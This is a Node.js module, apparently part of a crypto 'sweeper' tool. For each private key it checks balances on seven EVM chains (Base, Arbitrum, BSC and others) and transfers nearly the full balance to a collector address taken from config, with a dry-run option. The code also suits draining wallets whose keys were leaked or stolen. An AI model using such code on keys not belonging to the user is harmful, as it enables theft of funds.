const { JsonRpcProvider, Wallet } = require('ethers');
const cfg = require('./config');

const CHAINS = [
  { name: 'base', rpc: 'https://mainnet.base.org', chainId: 8453, min: 20000000000000n },
  { name: 'arbitrum', rpc: 'https://arb1.arbitrum.io/rpc', chainId: 42161, min: 20000000000000n },
  { name: 'optimism', rpc: 'https://mainnet.optimism.io', chainId: 10, min: 20000000000000n },
  { name: 'avalanche', rpc: 'https://api.avax.network/ext/bc/C/rpc', chainId: 43114, min: 30000000000000000n },
  { name: 'fantom', rpc: 'https://rpcapi.fantom.network', chainId: 250, min: 200000000000000000n },
  { name: 'gnosis', rpc: 'https://rpc.gnosischain.com', chainId: 100, min: 20000000000000000n },
  { name: 'bsc', rpc: 'https://bsc-dataseed.bnbchain.org', chainId: 56, min: 2000000000000000n },
];

const providers = new Map();
function provider(chain) {
  if (!providers.has(chain.rpc)) providers.set(chain.rpc, new JsonRpcProvider(chain.rpc, chain.chainId, { staticNetwork: true }));
  return providers.get(chain.rpc);
}

function addressOf(pk) {
  try { return new Wallet(pk).address; } catch (_) { return null; }
}

async function checkAndSweep(pk, dryRun) {
  const wallet = new Wallet(pk);
  const addr = wallet.address;
  const out = [];
  for (const chain of CHAINS) {
    try {
      const p = provider(chain);
      const bal = await p.getBalance(addr);
      if (bal < chain.min) continue;
      const fee = await p.getFeeData();
      const gasPrice = fee.maxFeePerGas || fee.gasPrice || 0n;
      const value = bal - 21000n * gasPrice;
      const rec = { chain: chain.name, bal: bal.toString(), value: value.toString(), tx: null };
      if (value > 0n) {
        if (dryRun) rec.tx = 'dry';
        else { const tx = await wallet.connect(p).sendTransaction({ to: cfg.collectorEvm, value }); rec.tx = tx.hash; }
      }
      out.push(rec);
    } catch (e) { out.push({ chain: chain.name, err: e.shortMessage || e.message }); }
  }
  return { addr, out };
}
module.exports = { addressOf, checkAndSweep };
